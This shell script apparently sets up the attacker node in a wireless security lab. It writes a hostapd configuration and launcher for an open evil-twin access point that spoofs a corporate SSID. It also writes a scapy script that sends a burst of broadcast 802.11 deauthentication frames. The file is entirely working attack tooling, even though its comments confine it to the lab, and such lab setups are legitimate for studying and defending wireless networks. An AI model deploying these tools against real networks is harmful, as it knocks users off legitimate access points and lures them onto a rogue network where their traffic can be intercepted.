#!/bin/sh
# attacker: role attacker. Runs an evil twin advertising the corporate SSID with NO security (open).
# Its BSSID is wlan0's assigned MAC. Started by the "run the evil twin" attack. Attacks stay in this lab.
pkill lldpd 2>/dev/null
sysctl -qw net.ipv6.conf.all.disable_ipv6=1
ip route del default dev eth0 2>/dev/null || true
mkdir -p /opt
cat > /opt/twin.conf <<'CONF'
interface=wlan0
driver=nl80211
ssid=pyite-corp
hw_mode=g
channel=11
ctrl_interface=/var/run/hostapd
CONF
cat > /opt/run-twin.sh <<'RUN'
#!/bin/sh
pkill -x hostapd 2>/dev/null; for i in $(seq 50); do pgrep -x hostapd >/dev/null || break; sleep 0.2; done
ip link set wlan0 up 2>/dev/null || true
(hostapd -dd /opt/twin.conf > /var/log/twin.log 2>&1 &)
sleep 2; echo "evil twin on the air: SSID pyite-corp (OPEN) on channel 11"
RUN
chmod +x /opt/run-twin.sh
# A short, counted burst of broadcast deauthentication frames (observation only; within the traffic budget).
cat > /opt/run-deauth.sh <<'RUN'
#!/bin/sh
ip link set mon0 up 2>/dev/null
timeout 10 python3 - <<'PY'
from scapy.all import RadioTap, Dot11, Dot11Deauth, sendp
pkt = RadioTap()/Dot11(addr1="ff:ff:ff:ff:ff:ff", addr2="02:00:00:00:ee:01", addr3="02:00:00:00:ee:01")/Dot11Deauth(reason=7)
sendp(pkt, iface="mon0", count=20, inter=0.05, verbose=0)
print("sent 20 deauth frames")
PY
RUN
chmod +x /opt/run-deauth.sh
